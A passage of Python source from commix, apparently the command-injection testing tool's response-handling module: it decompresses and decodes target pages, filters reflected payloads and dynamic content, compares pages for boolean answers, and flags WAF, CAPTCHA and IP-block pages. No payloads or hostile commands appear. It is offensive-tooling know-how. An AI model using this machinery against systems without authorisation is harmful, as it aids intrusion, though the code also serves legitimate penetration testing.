  part-encoded and is now only a way to damage a command that contains a per-cent sign.
  """
  for seq in [settings.END_LINE.CRLF, settings.END_LINE.CR, settings.END_LINE.LF]:
    payload = payload.replace(seq, _urllib.parse.quote(seq).lower())

  return payload

"""
Process HTTP response content: handle decompression and encode/decode page content.
"""
"""
Asked for uncompressed from here on, said once - and the page a WAF answer is measured against is the
one it was, compressed, so it is dropped rather than compared with pages that are not.
"""
def _stop_page_compression():
  if settings.PAGE_COMPRESSION:
    settings.PAGE_COMPRESSION = False
    settings.WAF_CHECK_BASELINE = ""
    warn_msg = "Page decompression failed, turning off page compression."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
A gzip page whose compressed data ends where it should, with only the checksum and size after it cut
short - or None, where the cut is in the page itself and what came before it is only part of a page.
"""
def _gzip_without_trailer(body, cap):
  if len(body) < 10 or body[:2] != b"\x1f\x8b" or body[2:3] != b"\x08":
    return None
  flags, position = bytearray(body[3:4])[0], 10
  if flags & 4:
    extra = bytearray(body[position:position + 2])
    if len(extra) < 2:
      return None
    position += 2 + (extra[0] | extra[1] << 8)
  for flag in (8, 16):
    if flags & flag:
      end = body.find(b"\x00", position)
      if end < 0:
        return None
      position = end + 1
  if flags & 2:
    position += 2
  decompressor = zlib.decompressobj(-zlib.MAX_WBITS)
  try:
    page = decompressor.decompress(body[position:], cap + 1)
  except zlib.error:
    return None
  return page if decompressor.eof else None

def decompress_page(body, content_encoding):
  """
  A page as it was written, from the encoding it arrived in.

  Every decoder is stopped at the size a page is allowed to reach: a few hundred bytes can name
  gigabytes, and reading that whole is how a target empties the memory of the machine testing it.
  """
  content_encoding = (content_encoding or "").lower()
  if content_encoding not in ("gzip", "x-gzip", "deflate", "br", "zstd"):
    return body
  cap = settings.MAX_PAGE_SIZE
  original = body
  try:
    if content_encoding == "deflate":
      # Raw deflate, read in bounded steps rather than expanded whole and measured afterwards.
      # Raw deflate first, then the zlib-wrapped form the specification actually names.
      try:
        decompressor = zlib.decompressobj(-15)
        body = decompressor.decompress(body, cap + 1)
      except zlib.error:
        decompressor = zlib.decompressobj(15)
        body = decompressor.decompress(body, cap + 1)
      if len(body) > cap:
        raise ValueError("size too large")
      body += decompressor.flush()
      if len(body) > cap:
        raise ValueError("size too large")
    elif content_encoding == "br":
      if settings.BROTLI_DECODER is None:
        raise ValueError("no brotli decoder available")
      # Bounded where it is read, the way the encodings around it are: the decoder's own ceiling is
      # a default of its own, and the two part as soon as what this run will read moves off it.
      body = settings.BROTLI_DECODER.decompress(body, cap + 1)
      if len(body) > cap:
        raise ValueError("size too large")
    elif content_encoding == "zstd":
      if settings.ZSTD_DECODER is None:
        raise ValueError("no zstandard decoder available")
      decompressor = settings.ZSTD_DECODER.ZstdDecompressor(options={settings.ZSTD_DECODER.DecompressionParameter.window_log_max: 23})
      body = decompressor.decompress(body, max_length=cap + 1)
      if len(body) > cap:
        raise ValueError("size too large")
      if not decompressor.eof:
        raise ValueError("incomplete stream")
    else:
      try:
        with contextlib.closing(gzip.GzipFile(fileobj=io.BytesIO(body), mode="rb")) as gz:
          body = gz.read(cap + 1)
      except EOFError:
        # Cut short in the eight bytes after the page, not in the page: what it holds is the whole page.
        body = _gzip_without_trailer(body, cap)
        if body is None:
          raise
        _stop_page_compression()
      if len(body) > cap:
        raise ValueError("size too large")
  except Exception:
    # A page that is not what it says it is: said once, and asked for uncompressed from here on,
    # rather than arriving in the same state and failing the same way for the rest of the run.
    _stop_page_compression()
    # Handed back as it arrived rather than half-expanded: what was read of it says nothing about
    # the page, and the next request asks for one that needs no expanding at all.
    return original
  return body

def normalize_charset(charset, warn=True):
  """
  The name a page declares itself in, as a name the platform actually has.

  What a page says about its own encoding is written by hand as often as not: it arrives with the
  media type still attached, misspelled, aliased, or naming nothing at all. Anything that cannot be
  decoded with in the end is refused, rather than used to read every page of the run wrongly.
  """
  if not charset:
    return None
  charset = str(charset).lower()
  for delimiter in (";", ",", "("):
    if delimiter in charset:
      charset = charset[:charset.find(delimiter)].strip()
  charset = charset.replace("&quot", "")

  # Transpositions of a number that is nearly always '8859', and one that is nearly always '2312'.
  for typo, correction in (("8858", "8859"), ("8559", "8859"), ("8895", "8859"), ("5889", "8859"), ("5589", "8859"), ("2313", "2312")):
    if typo in charset:
      charset = charset.replace(typo, correction)
      break
  else:
    if charset.startswith("x-"):
      charset = charset[len("x-"):]
    elif "windows-cp" in charset:
      charset = charset.replace("windows-cp", "windows")

  if charset.startswith("8859"):
    charset = "iso-" + charset
  elif charset.startswith("cp-"):
    charset = "cp" + charset[3:]
  elif charset.startswith("euc-"):
    charset = "euc_" + charset[4:]
  elif charset.startswith("windows") and not charset.startswith("windows-"):
    charset = "windows-" + charset[7:]
  elif charset.find("iso-88") > 0:
    charset = charset[charset.find("iso-88"):]
  elif charset.startswith("is0-"):
    charset = "iso" + charset[4:]
  elif charset.find("ascii") > 0:
    charset = "ascii"
  elif charset.find("utf8") > 0:
    charset = "utf8"
  elif charset.find("utf-8") > 0:
    charset = "utf-8"

  if charset in settings.CHARSET_ALIASES:
    charset = settings.CHARSET_ALIASES[charset]
  elif charset in ("null", "{charset}", "charset", "*") or not re.search(r"\w", charset):
    return None

  try:
    codecs.lookup(charset)
  except (LookupError, ValueError):
    # A charset carrying a NUL is not a charset - and it is the target that chose it.
    return None
  try:
    str(b"commix", charset)
  except (UnicodeDecodeError, LookupError):
    if warn and settings.VERBOSITY_LEVEL != 0:
      warn_msg = "Invalid web page charset '" + charset + "'."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    return None
  return charset

def heuristic_charset(page):
  """
  What a page looks like it is written in, where it says nothing about itself.
  """
  if settings.CHARSET_DETECTOR is None or not page:
    return None
  try:
    return normalize_charset(settings.CHARSET_DETECTOR(page[:settings.HEURISTIC_PAGE_SIZE_THRESHOLD]).get("encoding"), warn=False)
  except Exception:
    return None

"""
A byte the page's own encoding cannot read, written down as the escape that spells it out.

Thrown away instead, every unreadable byte comes back as the one replacement character, and output
read off a page stops being the bytes the target sent - 'caf\xc3\xa9' and 'caf\xff\xfe' arrive
as the same two characters, and neither is recoverable. Written out, the byte is still there.
"""
# How the page being read in this thread was read: whether a byte of it had to be written out, and whether it was read a byte to a character.
_page_reading = threading.local()

def _keep_unreadable_bytes(error):
  _page_reading.kept_bytes = True
  kept = "".join(settings.UNREADABLE_BYTE_FORMAT % _ for _ in bytearray(error.object[error.start:error.end]))
  return (kept, error.end)

codecs.register_error(settings.UNREADABLE_BYTE_HANDLER, _keep_unreadable_bytes)

"""
The bytes an unreadable escape stands for, back as themselves.

Only a byte past ASCII is ever written out that way, so the text a target meant to send is left
alone - an escape it printed itself spells a character the page could read perfectly well.

>>> restored_unreadable_bytes("caf\\xc3\\xa9")
'caf\xc3\xa9'
>>> restored_unreadable_bytes("plain \\x41 text")
'plain \\x41 text'
"""
# Noted as each page is read: a codec that reads the two bytes of one UTF-8 character as two characters reads every byte as one.
def _note_page_reading(codec, kept_bytes=False):
  try:
    single_byte = len(b"\xc3\xa9".decode(codec, "replace")) == 2
  except (LookupError, TypeError):
    single_byte = False
  _page_reading.single_byte, _page_reading.kept_bytes = single_byte, kept_bytes

"""
An output taken from the page being read, as the target printed it. The bytes the page's encoding
could not read are put back only where one could not be, and characters are read again as UTF-8
only where they are bytes - put back, or read one to a character. A page read whole in its encoding
already holds what the target printed, a '\\xNN' and a character that looks like UTF-8 included.
"""
def output_as_printed(text):
  kept_bytes = getattr(_page_reading, "kept_bytes", False)
  if kept_bytes:
    text = restored_unreadable_bytes(text)
  if kept_bytes or getattr(_page_reading, "single_byte", False):
    text = decoded_byte_output(text)
  return text

def restored_unreadable_bytes(text):
  if not isinstance(text, str) or "\\x" not in text:
    return text
  return re.sub(settings.UNREADABLE_BYTE_REGEX, lambda _: chr(int(_.group(1), 16)), text)

"""
The page a boolean answer is read against.

It has to be what the same request returns without a payload, which is the page kept at startup
only while the parameter still carries the value it arrived with. Where the sink turned out not to
need that value, a short random one stands in for it in every later request, and a target that
writes the value back answers the two differently whatever the payload did - so a true answer never
reads like the page it is compared against and every boundary is thrown away as one that broke the
sink. Asked once per value that stands in, the way the reference for this keeps one answer per
shape of request rather than one per test.
"""
def comparison_baseline(url, http_request_method):
  if not settings.TESTABLE_VALUE_OPTIMIZED:
    return settings.ORIGINAL_PAGE or ""
  if settings.STAND_IN_PAGE_FOR != settings.TESTABLE_VALUE:
    settings.STAND_IN_PAGE_FOR = settings.TESTABLE_VALUE
    settings.STAND_IN_PAGE = requests.page_without_payload(url, http_request_method) or settings.ORIGINAL_PAGE or ""
  return settings.STAND_IN_PAGE

"""
Per-cent escapes read as the characters they stand for, except where one runs into a marker.

What a command printed is bytes, not a page: a per-cent sign in its output is one it printed, and
the two characters behind it belong to whatever came next - the marker a technique closes the
output with, where the output ends on one. Read together, those three became a single byte, the
marker was no longer whole and the output came back as nothing at all: an output ending in '%'
and a marker beginning 'EF' lost both, while the same output and a marker beginning 'UZ' came
back as it was. An escape is left as it stands wherever reading it would reach into the marker,
and every other one is read the way a page carrying encoded text needs it read.
"""
def percent_decoded(body, guard=None):
  if isinstance(guard, str):
    guard = guard.encode(settings.DEFAULT_CODEC)
  def decoded(match):
    if guard and any(body.startswith(guard, match.start() + offset) for offset in (1, 2)):
      return match.group(0)
    return codecs.decode(match.group(1), "hex")
  return re.sub(b"(?i)%([0-9a-f]{2})", decoded, body)

"""
A page's text with its per-cent escapes read once more - where the reader that handed it over had not
already read them, which it does for every text page, and never in a way that reaches into the marker.
"""
def percent_decoded_once(text, response, guard=None):
  try:
    if "text/" in (response.info().get(settings.CONTENT_TYPE) or "").lower():
      return text
  except Exception:
    pass
  return percent_decoded(text.encode(settings.DEFAULT_CODEC, errors="replace"), guard).decode(settings.DEFAULT_CODEC, errors="replace")

def decode_page_body(body, response=None, percent_decode=True, entity_decode=True, guard=None):
  """
  A page already read from its response, as text: decompressed if it was compressed, and read in
  the encoding it declares.

  Used where the body is in hand rather than the response - a page kept for later, or one read once
  and handed on to whoever reads it next.
  """
  content_encoding = content_type = ""
  if response is not None:
    try:
      content_encoding = response.info().get("Content-Encoding") or ""
      content_type = (response.info().get(settings.CONTENT_TYPE) or "").lower()
    except Exception:
      content_encoding = content_type = ""
  body = decompress_page(body, content_encoding)

  """
  What the page is written in, from what it says about itself.

  A page declares its charset twice - in the header it was served with and in its own head - and
  the two disagree often enough that agreeing is what makes either believable. One on its own is
  taken where the other is silent; two that differ are both discarded, and what the page looks like
  is asked for instead.
  """
  if menu.options.codec:
    page_encoding = settings.DEFAULT_CODEC
  else:
    http_charset = meta_charset = None
    if "charset=" in content_type:
      http_charset = normalize_charset(content_type.split("charset=")[-1])
    if isinstance(body, bytes):
      declared = re.search(settings.META_CHARSET_REGEX, body.decode(settings.DEFAULT_CODEC, errors="replace"))
      meta_charset = normalize_charset(declared.group("result")) if declared else None
    if (any((http_charset, meta_charset)) and not all((http_charset, meta_charset))) or (http_charset == meta_charset and all((http_charset, meta_charset))):
      page_encoding = http_charset or meta_charset
    else:
      page_encoding = None

  """
  A page is written for a browser, which reads an entity and a per-cent escape as the character
  each stands for - so what the target wrote is not what arrived, and the marker a technique looks
  for would be searched for in text the target never sent.
  """
  if isinstance(body, bytes) and "text/" in content_type:
    if entity_decode and b"&#" in body:
      body = re.sub(b"(?i)&#x([0-9a-f]{1,2});", lambda _: codecs.decode(_.group(1) if len(_.group(1)) == 2 else b"0" + _.group(1), "hex"), body)
      body = re.sub(b"&#(\\d{1,3});", lambda _: bytes(bytearray([int(_.group(1))])) if int(_.group(1)) < 256 else _.group(0), body)
    if percent_decode and b"%" in body:
      body = percent_decoded(body, guard)
    if entity_decode:
      body = re.sub(b"&([A-Za-z][A-Za-z0-9]{1,31});", lambda _: bytes(bytearray([settings.HTML_ENTITIES[_.group(1).decode("ascii", errors="replace")]])) if settings.HTML_ENTITIES.get(_.group(1).decode("ascii", errors="replace"), 256) < 256 else _.group(0), body)
    page_encoding = page_encoding or heuristic_charset(body)
    if (page_encoding or "").lower() == "utf-8-sig":
      page_encoding = "utf-8"
      if body.startswith(b"\xef\xbb\xbf"):
        body = body[3:]

  if page_encoding:
    settings.DEFAULT_PAGE_ENCODING = page_encoding
  """
  Each encoding is tried as it stands, and only what none of them can read falls back on writing the
  byte out. Read with a replacement character instead, the first encoding never fails - so the one
  after it was never reached, and a page it could have read was taken in the wrong one regardless.
  """
  for codec in (page_encoding or settings.DEFAULT_PAGE_ENCODING or settings.DEFAULT_CODEC, settings.DEFAULT_CODEC):
    try:
      text = body.decode(codec)
      _note_page_reading(codec)
      return text
    except (UnicodeDecodeError, LookupError, TypeError):
      continue
  try:
    _note_page_reading(settings.DEFAULT_CODEC)
    return body.decode(settings.DEFAULT_CODEC, errors=settings.UNREADABLE_BYTE_HANDLER)
  except (LookupError, TypeError):
    return ""

"""
The page with everything that is not its text taken out: scripts, styles, comments and the tags
themselves.

What a target prints from a command it ran is text, and a page is mostly not. A few characters of
output against kilobytes of layout is a difference too small to read as one - which is how a
parameter that plainly reaches a shell comes back as one that changes nothing.
"""
def filtered_page_content(page, only_text=True, split=settings.SINGLE_WHITESPACE):
  if not isinstance(page, str):
    return page
  page = re.sub(r"(?si)<script.+?</script>|<!--.+?-->|<style.+?</style>" + (r"|<[^>]+>|\t|\n|\r" if only_text else ""), split, page)
  page = re.sub(re.escape(split) + r"{2,}", split, page)
  return page.strip().strip(split)

# The alphanumeric run at either end of a marking, which would otherwise start or stop mid-word.
def _trim_alphanum(value):
  while value and value[-1].isalnum():
    value = value[:-1]
  while value and value[0].isalnum():
    value = value[1:]
  return value

"""
Note where a page differs from itself between two identical requests, by what sits either side of
the part that moved - a timestamp, a counter, a token - so the same region can be taken out of
every sample compared later on.
"""
def find_dynamic_content(first_page, second_page):
  settings.DYNAMIC_MARKINGS = []
  if not first_page or not second_page:
    return
  try:
    blocks = list(difflib.SequenceMatcher(None, first_page, second_page).get_matching_blocks())
  except (MemoryError, TypeError, ValueError):
    return
  # What is too short to anchor on is not a region, it is a coincidence.
  blocks = [block for block in blocks if block[2] > 2 * settings.DYNAMICITY_BOUNDARY_LENGTH]
  if not blocks:
    return
  blocks.insert(0, None)
  blocks.append(None)
  for index in range(len(blocks) - 1):
    before, after = blocks[index], blocks[index + 1]
    prefix = first_page[before[0]:before[0] + before[2]] if before else None
    suffix = first_page[after[0]:after[0] + after[2]] if after else None
    if prefix is None and after[0] == 0:
      continue
    if suffix is None and (before[0] + before[2] >= len(first_page)):
      continue
    if prefix and suffix:
      prefix = prefix[-settings.DYNAMICITY_BOUNDARY_LENGTH:]
      suffix = suffix[:settings.DYNAMICITY_BOUNDARY_LENGTH]
      for page in (first_page, second_page):
        match = re.search(r"(?s)" + re.escape(prefix) + r"(.+?)" + re.escape(suffix), page)
        if match:
          infix = match.group(1)
          if infix[:1].isalnum():
            prefix = _trim_alphanum(prefix)
          if infix[-1:].isalnum():
            suffix = _trim_alphanum(suffix)
          break
    marking = (prefix or None, suffix or None)
    if marking not in settings.DYNAMIC_MARKINGS:
      settings.DYNAMIC_MARKINGS.append(marking)

"""
Take the regions that move on their own out of a page, so what is left is the part a parameter
could be responsible for.
"""
def remove_dynamic_content(page):
  if not page:
    return page
  for prefix, suffix in settings.DYNAMIC_MARKINGS:
    if prefix is None and suffix is None:
      continue
    elif prefix is None:
      page = re.sub(r"(?s)^.+?" + re.escape(suffix), suffix.replace("\\", r"\\"), page)
    elif suffix is None:
      page = re.sub(r"(?s)" + re.escape(prefix) + r".+$", prefix.replace("\\", r"\\"), page)
    else:
      page = re.sub(r"(?s)" + re.escape(prefix) + r".+?" + re.escape(suffix), prefix.replace("\\", r"\\") + suffix.replace("\\", r"\\"), page)
  return page

"""
The page's own title, or nothing where it has none.

A page can carry a counter, a session id and an advert and still be the same page, while its title is
the one line that names what the target decided to render - so where everything else moves, the title
is what a yes and a no can still be told apart by.
"""
def page_title(page):
  match = re.search(r"(?i)<title\b[^>]*>(?P<result>[^<]*)</title>", page or "")
  return (match.group("result") or "").strip() if match else ""

"""
How alike two pages are, from 0 to 1.

Counted over the characters the two have in common rather than the order they arrive in, because
the ordered reading leaves out every character making up more than one percent of the page: a body
ending in a long run of few distinct characters - base64, hexadecimal, decimals - has every one of
them left out that way, and two such pages a single byte apart read as half alike. A pair too large
to read character by character at all is answered by their lengths, which is the one reading that
costs nothing.
"""
def page_ratio(first, second):
  if first is None or second is None:
    return 0.0
  if first == second:
    return 1.0
  if not first or not second:
    return 0.0
  if max(len(first), len(second)) > settings.MAX_COMPARISON_LENGTH:
    ratio = 1.0 * len(first) / len(second)
    return ratio if ratio <= 1 else 1.0 / ratio
  try:
    return difflib.SequenceMatcher(None, first, second).quick_ratio()
  except (MemoryError, TypeError, ValueError):
    return 0.0

"""
The page as it is worth comparing: without the regions that move by themselves, and - where
'--text-only' was given - without the layout they sit in either, or - where '--titles' was given -
nothing but the line that names what was rendered.
"""
def comparable_page(page):
  # What a reflected value was taken out as is not the page's own text, and an unfiltered page carries the value itself.
  if page and settings.REFLECTED_VALUE_MARKER:
    page = page.replace(settings.REFLECTED_VALUE_MARKER, "")
  if menu.options.titles:
    return page_title(page)
  if menu.options.text_only:
    page = filtered_page_content(page)
  return remove_dynamic_content(page)

# How much of the page is the text a command's output would show up in.
def page_text_percent(page):
  if not page:
    return 100.0
  return 100.0 * len(filtered_page_content(page)) / len(page)

def process_page_content(response, action, guard=None):
  try:
    # No further than a page may reach, as on the way a page is first read: an error page is a page too.
    page = response.read(settings.MAX_PAGE_SIZE)
  except _http_client.IncompleteRead as err_msg:
    requests.request_failed(err_msg)
    page = err_msg.partial

  # Handle compressed content
  content_encoding = response.info().get('Content-Encoding')
  try:
    response.close()
  except Exception:
    pass
  # Read as text the one way every page is read: decompressed, in the charset the page and its
  # header agree on, with what a browser would resolve already resolved.
  if action != "encode":
    page = decode_page_body(page, response, percent_decode=not settings.CRAWLING, guard=guard)
    # A page that writes everything in lower case writes the marker that way too.
    if guard and page and guard not in page and guard.lower() in page:
      page = page.replace(guard.lower(), guard)
    return page

  page = decompress_page(page, content_encoding)

  # Encode page content, in what the page said it is written in - unless the user named a codec of
  # their own with '--codec', which outranks whatever the page declares.
  content_type = (response.info().get(settings.CONTENT_TYPE) or "").lower()
  declared = normalize_charset(content_type.split("charset=")[-1], warn=False) if "charset=" in content_type and not menu.options.codec else None
  chosen = settings.DEFAULT_CODEC if menu.options.codec else (declared or settings.DEFAULT_PAGE_ENCODING or settings.DEFAULT_CODEC)
  error_occurred = False
  err_msg = ""
  """
  What the page declares is a claim, and a claim can be wrong.

  The codec commix was configured with is not a claim, so a failure there is worth stopping for -
  but a page that names an encoding it does not honour is the target's mistake, and reading it the
  configured way is a better answer than abandoning the run over it.
  """
  for codec in (chosen, settings.DEFAULT_CODEC):
    try:
      if action == "encode" and isinstance(page, str):
        return page.encode(codec, errors="replace")
      else:
        text = page.decode(codec)
        _note_page_reading(codec)
        return text
    except (UnicodeEncodeError, UnicodeDecodeError) as err:
      err_msg = "The " + str(err).split(":")[0] + ". "
    except (LookupError, TypeError) as err:
      err_msg = "The '" + str(codec) + "' is " + str(err).split(":")[0] + ". "
    if codec == settings.DEFAULT_CODEC:
      error_occurred = True
      break

  """
  A page none of the encodings could read is still the target's own bytes, so they are written out
  rather than given up on - the same last resort the body read for its text falls back on. Read with
  a replacement character instead, what a command printed stopped being what the target sent.
  """
  if isinstance(page, bytes):
    try:
      _note_page_reading(settings.DEFAULT_CODEC)
      return page.decode(settings.DEFAULT_CODEC, errors=settings.UNREADABLE_BYTE_HANDLER)
    except (LookupError, TypeError):
      pass

  # If there was an error, advise the user
  if error_occurred:
    err_msg += "Re-run with"
    if menu.options.codec is None:
      err_msg += "out"
    err_msg += " option '--codec'."
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)

"""
The payload as a pattern that still matches what the target made of it.

Its alphanumeric runs are kept as they are and whatever sat between them is left open, because that
is the part a target rewrites: a space arriving as '+', a character escaped on the way back, a
filter that upper-cased what it passed on. The runs themselves are what the payload is recognised
by. Nothing is built from a payload with no such run - an open pattern alone matches every page at
every position, and would take the page out rather than the reflection in it.
"""
def reflection_pattern(payload):
  parts = [re.escape(part) for part in re.split(r"[^A-Za-z0-9]+", payload) if part]
  if not parts:
    return None
  if len(parts) > settings.REFLECTED_MAX_PATTERN_PARTS:
    half = settings.REFLECTED_MAX_PATTERN_PARTS // 2
    parts = parts[:half] + parts[-half:]
  return settings.REFLECTED_GAP_REGEX.join(parts)

"""
A value given as an escape, as the character it stands for.

A newline or a tab cannot be put into an option on most shells without the shell eating it first, so
it is written "\\n" - two characters, which no request data holds, leaving the delimiter unused and
the parameters it was meant to split reported as absent instead.

Read left to right in one pass, so an escaped backslash shields what follows rather than being
decoded a second time, and with nothing but the whitespace escapes in the mapping: a NUL or a
non-ASCII byte in a value is the byte it is, not an escape to be rewritten.
"""
def decode_string_escape(value):
  if not value or "\\" not in value:
    return value
  mapping = dict((repr(_).strip("'"), _) for _ in string.whitespace.replace(settings.SINGLE_WHITESPACE, ""))
  mapping["\\\\"] = "\\"
  return re.sub("|".join(re.escape(_) for _ in ["\\\\"] + list(mapping)), lambda match: mapping[match.group(0)], value)

"""
Ignore payload reflections so they cannot trigger a false positive.

A page carrying the payload back differs from one that does not by the payload, whatever the command
did - so a technique reading an answer off two pages would be reading the reflection as well as the
answer. Taken out of both, and replaced by a marker rather than by what it replaces, so two payloads
of unequal length leave pages of equal length behind them.
"""
def remove_reflected_values(html_data, payload):
  if not payload or not html_data:
    return html_data
  decoded_payload = _urllib.parse.unquote_plus(payload)
  filtered = html_data
  # The payload exactly as it went out, which is the common case and costs one scan of the page.
  if decoded_payload and decoded_payload in filtered:
    filtered = filtered.replace(decoded_payload, settings.REFLECTED_VALUE_MARKER)
  # Then the payload as the target may have rewritten it, which only a pattern can find.
  if filtered == html_data:
    pattern = reflection_pattern(decoded_payload)
    if pattern:
      # Taken only where what matched is the length of a reflection rather than of a paragraph.
      cap = len(decoded_payload) * settings.REFLECTED_MAX_LENGTH_FACTOR + settings.REFLECTED_LENGTH_ALLOWANCE
      def _bounded(match):
        return settings.REFLECTED_VALUE_MARKER if len(match.group(0)) <= cap else match.group(0)
      try:
        filtered = re.sub("(?i)" + pattern, _bounded, filtered)
      except Exception:
        filtered = html_data
  if filtered != html_data and not settings.REFLECTIVE_VALUE_FOUND:
    settings.REFLECTIVE_VALUE_FOUND = True
    warn_msg = "The response appears to reflect the target parameter value(s). Filtering reflected content."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
  return filtered

"""
Returns header value ignoring the letter case
"""
def get_header(headers, key):
  value = None
  for name in (headers or {}):
    if name.upper() == key.upper():
      value = headers[name]
      break
  return value

"""
The shell or interpreter error a page is reporting, where it is reporting one.
"""
def extract_error_message(page, regexes=None):
  if not isinstance(page, str) or not any(hint in page for hint in settings.SHELL_ERROR_HINTS):
    return None
  try:
    import html
    unescape = html.unescape
  except ImportError:
    unescape = _html_parser.HTMLParser().unescape
  # The markup a message is wrapped in is the page's, not the shell's - and a message split across
  # tags is one the shell wrote in one piece. Lines are left alone, so the regexes stay within one.
  page = re.sub(r"[^\S\n]+", settings.SINGLE_WHITESPACE, re.sub(r"<[^>]{0,128}>", settings.SINGLE_WHITESPACE, unescape(page)))
  for regex in regexes or settings.SHELL_ERROR_REGEXES:
    match = re.search(regex, page)
    if match:
      candidate = match.group("result").strip().rstrip(".")
      if candidate:
        return candidate
  return None

"""
Say what the target answered with, where it answered with a shell or interpreter error.

Evidence that the payload reached a shell and was not understood there, which is a different answer
from a parameter that never reached one - and the run it belongs to is the one that ends "not
injectable" while a different separator would have worked.
"""
def parse_errors(page):
  message = extract_error_message(page)
  if message is None:
    return
  settings.SHELL_ERROR_SEEN = True
  if not menu.options.parse_errors or message in settings.PARSED_ERRORS:
    return
  settings.PARSED_ERRORS.add(message)
  warn_msg = "Parsed error message from the target's response: '" + message + "'."
  settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
Appends the WAF/CDN product name identified in 'page' (if any) to a warning message that already
ends in '.', as " ('<name>')." in its place - unidentified, the message is left as it stands.
"""
def _name_waf_in(message, page):
  waf_name = settings.WAF_IDENTIFIED or identify_waf_in_text(page)
  if waf_name:
    settings.WAF_IDENTIFIED = waf_name
    message = message[:-1] + " ('" + waf_name + "')."
  return message

"""
Checks regarding a recognition of generic "your ip has been blocked" messages.
"""
def blocked_ip(page):
  if not settings.BLOCKED_IP_DETECTED and re.search(settings.BLOCKED_IP_REGEX, page):
    settings.BLOCKED_IP_DETECTED = True
    settings.WAF_ENABLED = True
    persist_waf_finding()
    warn_msg = _name_waf_in("It appears the target server has blocked you.", page)
    settings.print_data_to_stdout(settings.print_bold_warning_msg(warn_msg))

"""
Checks regarding a potential browser verification protection mechanism.
"""
def browser_verification(page):
  if not settings.BROWSER_VERIFICATION and re.search(r"(?i)browser.?verification", page or ""):
    settings.BROWSER_VERIFICATION = True
    settings.WAF_ENABLED = True
    persist_waf_finding()
    warn_msg = _name_waf_in("Potential browser verification protection mechanism detected.", page)
    settings.print_data_to_stdout(settings.print_bold_warning_msg(warn_msg))

"""
Checks regarding a potential CAPTCHA protection mechanism.
"""
def captcha_check(page):
  if not settings.CAPTCHA_DETECED and re.search(r"(?i)captcha", page or ""):
    for match in re.finditer(r"(?si)<form.+?</form>", page):
      if re.search(r"(?i)captcha", match.group(0)):
        settings.CAPTCHA_DETECED = True
        settings.WAF_ENABLED = True
        persist_waf_finding()
        warn_msg = _name_waf_in("Potential CAPTCHA protection mechanism detected.", page)
        if settings.CRAWLING:
          settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
        settings.print_data_to_stdout(settings.print_bold_warning_msg(warn_msg))
        break

"""
Checking the reliability of the used payload message.
"""
def check_for_false_positive_result(false_positive_warning):
  # The search that was counting itself off in dots has just found what it was looking for, so its
  # line is finished - said so, rather than left hanging while the next line reports the finding.
  if settings.PROGRESS_LINE_OPEN:
    settings.print_data_to_stdout(" (done)")
  info_msg = "Identified a potential injection point on "
  info_msg += settings.CHECKING_PARAMETER + "."
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  info_msg = "Testing" + (" with a longer delay to rule out noise" if false_positive_warning else "")
  info_msg += " if the injection point is a false positive"  
  if settings.VERBOSITY_LEVEL != 0:
    info_msg = info_msg + "." + settings.END_LINE.LF
  else:
    info_msg = info_msg +", please wait..."
  settings.print_data_to_stdout(settings.END_LINE.CR + settings.print_info_msg(info_msg))

"""
False positive or unexploitable injection point detected.
"""
def unexploitable_point(retry_attempt=None, retry_total=None):
  if settings.VERBOSITY_LEVEL == 0:
    settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
  warn_msg = "Detected a false positive or unexploitable injection point. Trying for re-verification"
  warn_msg += (" (" + str(retry_attempt) + "/" + str(retry_total) + ").") if retry_attempt else "."
  settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
Url decode specific chars of the provided payload.
"""
def url_decode(payload):
  rep = {
          "%20": " ",
          "%2B": "+",
          settings.END_LINE.LF: settings.END_LINE.ESCAPED_LF
        }
  rep = dict((re.escape(k), v) for k, v in rep.items())
  pattern = re.compile("|".join(rep.keys()))
  payload = pattern.sub(lambda m: rep[re.escape(m.group(0))], payload)
  return payload

"""
Check current assessment phase.
"""
def assessment_phase():
  if settings.DETECTION_PHASE:
    if settings.CRAWLING_PHASE:
      return "crawling"
    else:
      return "detection"
  else:
    return "exploitation"

"""
Escape only the "$" sitting outside single quotes - single-quoted interpreter code (php -r '...', perl -e '...') is
already literal in both a shell and PHP, so a backslash there reaches the interpreter as a syntax error instead.
"""
def escape_unquoted_dollars(payload):
  escaped = []
  inside_single_quotes = False
  for char in payload:
    if char == "'":
      inside_single_quotes = not inside_single_quotes
    if char == "$" and not inside_single_quotes:
      escaped.append("\\")
    escaped.append(char)
  return "".join(escaped)

"""
Removing the first and/or last line of the html content (in case there are/is empty).
"""
def remove_empty_lines(content):
  # The empty lines themselves, and nothing else: the last line is not the text behind the last
  # newline, which searching for one carried off with it - a body holding a single newline was
  # emptied outright, and one not ending in a newline lost its closing line.
  if content.startswith(settings.END_LINE.LF):
    content = content[1:]
  if content.endswith(settings.END_LINE.LF):
    content = content[:-1]
  return content

"""
Build the vulnerability or session-resume message for a confirmed parameter.
"""
def vulnerable_message(url):
  message = ""
  if settings.LOAD_SESSION:
    message = "Resumed "
  message += settings.CHECKING_PARAMETER
  if settings.LOAD_SESSION:
    message += " injection point from stored session"
  else:
    message += " is vulnerable"
  message += "."
  if settings.CRAWLING:
    settings.CRAWLED_URLS_INJECTED.append(_urllib.parse.urlparse(url).netloc)
  return message

"""
Ask to keep testing others after a confirmed finding - True means stop (quit/break).
"""
def prompt_keep_testing(url):
  message = vulnerable_message(url) + " Do you want to keep testing the others (if any)? [y/N] "
  procced_option = common.read_input(message, default="N", check_batch=True)
  return procced_option in settings.CHOICE_NO

"""
Reduce a technique name to its bare name for the summary block's "Technique:" line -
drops the "command injection"/"injection" filler word and the trailing "technique" word.
"""
def summary_technique_label(technique):
  label = short_technique_label(technique)
  if label.endswith(" technique"):
    label = label[:-len(" technique")]
  label = label[0].upper() + label[1:]
  if technique == settings.INJECTION_TECHNIQUE.OOB and oob_channel_label():
    label += " (" + oob_channel_label() + ")"
  return label

"""
Name the channel an out-of-band finding came back over - a name lookup, or an HTTP(S) request.
"""
def oob_channel_label(transport=None):
  transport = transport or settings.OOB_TRANSPORT
  if not transport:
    return ""
  if transport == "dns":
    return "DNS"
  return (settings.OOB_SCHEME or "https").upper()

"""
